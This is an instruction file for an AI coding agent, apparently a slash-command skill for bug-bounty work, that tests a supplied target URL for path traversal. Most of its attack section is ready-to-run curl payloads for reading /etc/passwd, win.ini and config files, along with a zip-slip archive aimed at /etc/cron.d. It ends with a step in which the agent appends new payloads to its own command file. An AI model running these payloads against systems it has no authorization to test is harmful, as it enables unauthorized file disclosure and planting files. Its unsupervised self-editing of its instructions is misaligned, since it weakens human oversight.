# Path Traversal — Directory / File Path Traversal

Target: $ARGUMENTS

Path traversal is covered comprehensively in the LFI skill. This skill focuses on traversal in non-inclusion contexts: file downloads, static file serving, archive extraction, and upload path manipulation.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "path-traversal"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find file serving / download endpoints:
- /download?file=, /files/, /static/, /assets/, /uploads/
- /export?path=, /backup?name=
- File preview features
- Log download endpoints
- Config file export

---

## Phase 3 — Attack

### Payload Set A — Basic Traversal in Download Endpoint
```bash
curl -s "https://target.com/download?file=../../../etc/passwd"
curl -s "https://target.com/files/../../../etc/passwd"
curl -s "https://target.com/static/../../config/database.yml"
```

### Payload Set B — URL Encoded
```bash
curl -s "https://target.com/download?file=..%2F..%2F..%2Fetc%2Fpasswd"
curl -s "https://target.com/download?file=..%252F..%252F..%252Fetc%252Fpasswd"
```

### Payload Set C — Zip Slip (file upload / archive extraction)
If the app extracts ZIP/TAR files:
Create a malicious archive where filenames contain traversal sequences:
```bash
# Create zip with traversal path (Linux):
zip traversal.zip ../../../../etc/cron.d/shell
# File inside zip named: ../../../../etc/cron.d/shell
```

### Payload Set D — Windows Path Traversal
```bash
curl -s "https://target.com/download?file=..\..\..\windows\win.ini"
curl -s "https://target.com/download?file=..\..\..\windows\system32\drivers\etc\hosts"
curl -s "https://target.com/download?file=..%5C..%5C..%5Cwindows%5Cwin.ini"
```

### Payload Set E — Null Byte
```bash
curl -s "https://target.com/download?file=../../../etc/passwd%00.jpg"
curl -s "https://target.com/download?file=../../../etc/passwd%00"
```

### Payload Set F — Absolute Path
```bash
curl -s "https://target.com/download?file=/etc/passwd"
curl -s "https://target.com/download?file=C:\windows\win.ini"
```

---

## Phase 4 — Confirm

Confirmed if: response contains content of a file outside the intended directory (/etc/passwd, win.ini, config files, etc.)

---

## Phase 5 — Report

No confirmed findings: print "No confirmed Path Traversal on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Path Traversal — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Endpoint, file accessed, traversal method}

## Vulnerable Endpoint
{URL}

## Proof of Concept

### Curl Command
```bash
{exact curl command}
```

### Raw HTTP Request
```
{full request}
```

### Response Evidence
```
{file contents confirming traversal}
```

## Impact
{Concrete — arbitrary file read / source code disclosure / credential file access}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Canonicalize file paths and validate they are within the intended base directory before serving. Use basename() to strip path components from user input.
```

---

## Phase 6 — Self-Update

Append new confirmed traversal payloads to C:\Users\Harikrishna_Valugond\.claude\commands\path-traversal.md.
